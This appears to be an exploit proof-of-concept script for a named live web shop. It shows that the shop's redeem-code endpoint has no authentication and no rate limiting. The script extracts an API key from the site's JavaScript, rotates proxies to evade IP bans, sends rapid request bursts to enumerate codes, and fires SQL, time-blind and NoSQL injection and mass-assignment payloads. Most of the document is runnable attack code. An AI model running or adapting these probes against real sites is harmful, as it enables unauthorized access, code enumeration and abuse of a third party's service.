#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
hsagamestore 自研商城 · POST /api/vpn/gb_redeem 兑换码核销端点
—— 缺失身份校验 + 零频率限制 + 无码格式门/无 oracle + 注入阴性（全矩阵复现）

实测：2026-11-10 对 https://hsagamestore.com（finding#1346，补强 finding#1018）
评级：medium —— "零身份 + 无限速校验任意账号 GB 码"已证；"成功增发额度"未证（从未持有有效码）。

判据速查（全部命中才可下"可无限速枚举"结论）
  A 基线    GET  /api/zz-nope-<rand>   -> 404 / 22B {"detail":"Not Found"}
  B 方法    GET  /api/vpn/gb_redeem    -> 405 / 31B {"detail":"Method Not Allowed"}
  C 主判据  POST /api/vpn/gb_redeem    -> 200 / 69B {"success":false,"message":"❌ Code အမှား (Invalid Code)"}
            （不是 401/403/"先登录" => 无 Authorization 也进了兑换业务层）
  D uid     user_id="999999999"（不存在）-> 200 / 69B 与 C 逐字节同形 => 无存在性/归属校验
  E schema  body {}                     -> 422 / 170B；补两字段即 200 => 200 是真应用层结果非 WAF 伪造
  F 单点性  GET  /api/vpn/gb_keys/<uid> -> 403/22B Forbidden
            POST /api/vpn2/key/<uid>    -> 200/42B unauthorized
            GET  /api/admin/vpn/keys    -> 403/23B Admin only（带 key / key+X-User-ID / 伪 Bearer 均同）
            POST /api/vpn/claim         -> 无 key 403/50B；带 key 各种 schema 均 422/170B
  G 无频限  20x POST 零间隔              -> 20/20 200、0 个 429、无封禁/验证码（实测总 19.82s）
  H 无门    40x code 形态矩阵            -> 响应签名恒为 (200, 69B, 同文案) => 无长度/前缀/形态门、无存在性 oracle
  I 注入    类型混淆 22x + 时间盲 6x      -> 422/170B 或同签名；pg_sleep/SLEEP/WAITFOR 均 ~0.42s => 无 SQL/NoSQL 落地

前置
  1) X-API-Key 从前端主包现取（随构建轮换，勿抄死值）：
       JS=$(curl -sS "$BASE/" | grep -oE '/simg/[^"]*web2\.app\.[0-9a-f]+\.js' | head -1)
       curl -sS "$BASE$JS" -o app.js && grep -oE '[0-9a-f]{64}' app.js | head
  2) 出口必须走平台记录代理；直连常被 IP 级封禁（nginx HTML 403/162B 或 TLS EOF）
     => proxy_pool_control(action=rotate) 后重判，否则所有结论都是噪声。
  3) 请求头只带 User-Agent + X-API-Key：不带 Authorization / Cookie / initData。

失败常见原因
  401/403        => 已打补丁，或打到了别的 API 前缀（对照 app.js 里的真实路径）
  404/22B        => 端点下线 / 路径拼错
  422 恒不转 200 => body 字段名不对（从 bundle 反推 user_id/code）
  nginx HTML 403/162B => 出口 IP 被封，换出口重来（不是"端点有鉴权"）
  200 但文案变化  => 目标改版，重新采集响应签名再判
"""
import json
import time

import requests

BASE = "https://<target>"            # 实测 https://hsagamestore.com
KEY = "<64位hex，从前端 bundle 现取>"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
HEAD = {"User-Agent": UA, "X-API-Key": KEY}
PROXIES = None                       # 走平台记录代理：{"http": "...", "https": "..."}
VERIFY = True
UID = "5935660758"


def call(method, path, body=None, headers=None, timeout=30):
    h = dict(HEAD)
    if headers:
        h.update(headers)
    t0 = time.perf_counter()
    r = requests.request(method, BASE + path, headers=h, json=body,
                         timeout=timeout, proxies=PROXIES, verify=VERIFY)
    return r, time.perf_counter() - t0


def sig(r):
    return (r.status_code, len(r.content), r.text.strip())


def show(tag, r, dt):
    print(f"[{tag:<26}] {r.status_code:<3} {len(r.content):>5}B {dt:6.2f}s  {r.text[:150]!r}")


def post(body):
    return call("POST", "/api/vpn/gb_redeem", body,
                {"Content-Type": "application/json"})


def main():
    print(f"# target = {BASE}")

    # A 基线：排除兜底页 / 边缘伪造 200 / IP 级封禁
    r, dt = call("GET", "/api/zz-nope-59280x")
    show("A 基线随机路径", r, dt)

    # B 方法基线：路由真实存在且 POST-only
    r, dt = call("GET", "/api/vpn/gb_redeem")
    show("B GET 方法基线", r, dt)

    # C 主判据：零身份进业务层
    r, dt = post({"user_id": UID, "code": "ARC-PROBE-0000"})
    show("C 零身份 POST", r, dt)
    base_sig = sig(r)

    # D user_id 无存在性/归属校验
    r, dt = post({"user_id": "999999999", "code": "ARC-PROBE-0000"})
    show("D uid=999999999", r, dt)
    print("    D 与 C 同形:", sig(r) == base_sig)

    # E schema 校验先于业务：{} 应 422，补齐即 200
    r, dt = post({})
    show("E 空 body", r, dt)

    # F 兄弟端点对照：证明单点漏判而非全局免鉴权
    siblings = [
        ("GET", "/api/vpn/gb_keys/" + UID, None),
        ("POST", "/api/vpn2/key/" + UID, {}),
        ("GET", "/api/admin/vpn/keys", None),
        ("POST", "/api/vpn/claim", {}),
    ]
    for i, (m, p, b) in enumerate(siblings):
        r, dt = call(m, p, b)
        show(f"F 兄弟端点 {i + 1}", r, dt)

    # G 零频率限制：20 连发零间隔
    t0 = time.perf_counter()
    codes = []
    for i in range(20):
        r, _ = post({"user_id": UID, "code": f"RATE2-{i:03d}"})
        codes.append(r.status_code)
    span = time.perf_counter() - t0
    print(f"[G 无频限 20 连发] 200={codes.count(200)}/20, "
          f"429={codes.count(429)}, 总耗时 {span:.2f}s")

    # H 无码格式门 / 无存在性 oracle：40 发形态矩阵
    shapes = [
        "A", "AA", "A" * 255,
        "GB-AAAA-BBBB", "HSA-4FRM-AENY", "ARC-PROBE-0000", "VPN-TEST-0001",
        "FREE-AAAA-BBBB", "GIFT-AAAA-BBBB", "CODE-AAAA-BBBB",
        "gb_aaaa_bbbb", "gb-aaaa-bbbb",
        "123456789012", "550e8400-e29b-41d4-a716-446655440000",
        "YWJjZGVmZ2hpamtsbW5vcA==", "test@example.com",
        "https://example.com/x", "码码码码", " ab ", "a/b", "a;b",
        "' OR 1=1--", "' OR '1'='1", "%", "*", "_", "",
        "HSA-AAAA-BBBB", "HSA-4FRM-AENY", "A" * 300,
        "ABC-1234", "abc-1234", " ABC-1234 ", "GB-", "-GB", "0", "0000-0000",
        "GB-0000-0000", "<script>", "${7*7}",
    ]
    buckets = {}
    for c in shapes:
        r, _ = post({"user_id": UID, "code": c})
        buckets.setdefault(sig(r), []).append(repr(c)[:40])
    print(f"[H 形态矩阵] 发 {len(shapes)} 个，唯一响应签名 {len(buckets)} 个")
    for s, cs in buckets.items():
        print(f"    签名 {s[0]}/{s[1]}B x{len(cs)} 例: {cs[:3]}")

    # I-1 类型混淆 / mass-assignment：应 422 或同文案
    confusions = [
        {"code": None}, {"code": ["A"]}, {"code": {"$ne": None}},
        {"code": True}, {"code": 1},
        {"user_id": 0}, {"user_id": -1}, {"user_id": ["1"]},
        {"user_id": None}, {"user_id": {"$gt": 0}},
        {"user_id": "1 OR 1=1"}, {"user_id": ""}, {"user_id": True},
        {"data": {"user_id": "1", "code": "A"}},
        {"payload": {"user_id": "1", "code": "A"}},
        {"body": {"user_id": "1", "code": "A"}},
        {"key_data": "x"}, {"sn": "x"}, {"gb_amount": 999}, {"admin": True},
        {"user_id": "1", "code": "A", "gb_amount": 999999},
        {"user_id": "1", "code": "A", "admin": True, "status": "used"},
    ]
    for patch in confusions:
        body = {"user_id": UID, "code": "ARC-PROBE-0000"}
        body.update(patch)
        r, _ = post(body)
        print(f"[I-1 类型混淆] {json.dumps(patch, ensure_ascii=False)[:52]:<52} -> {r.status_code}/{len(r.content)}B")

    # I-2 时间盲：SQL/NoSQL 注入应无延迟分叉（首发含 TLS 建连，重放看稳态）
    blinds = [
        "'||(SELECT 1 FROM pg_sleep(5))||'",
        "';SELECT pg_sleep(5)--",
        "' AND SLEEP(5)-- -",
        "';WAITFOR DELAY '0:0:5'--",
        "^.*$",
        {"$ne": None},
    ]
    for c in blinds:
        r, dt = post({"user_id": UID, "code": c})
        r2, dt2 = post({"user_id": UID, "code": c})
        print(f"[I-2 时间盲] {str(c)[:42]:<42} {r.status_code}/{len(r.content)}B "
              f"首发 {dt:.2f}s 重放 {dt2:.2f}s")

    print("\n# 判据：C=200/69B 且 D 同形 且 E=422/170B 且 G 无 429 且 H 唯一签名 => "
          "零身份 + 任意 uid + 无限速枚举成立")
    print("# 未证部分：从未持有有效 GB 码 => '成功增发额度' 仍是条件性推断；码空间强度未知")


if __name__ == "__main__":
    main()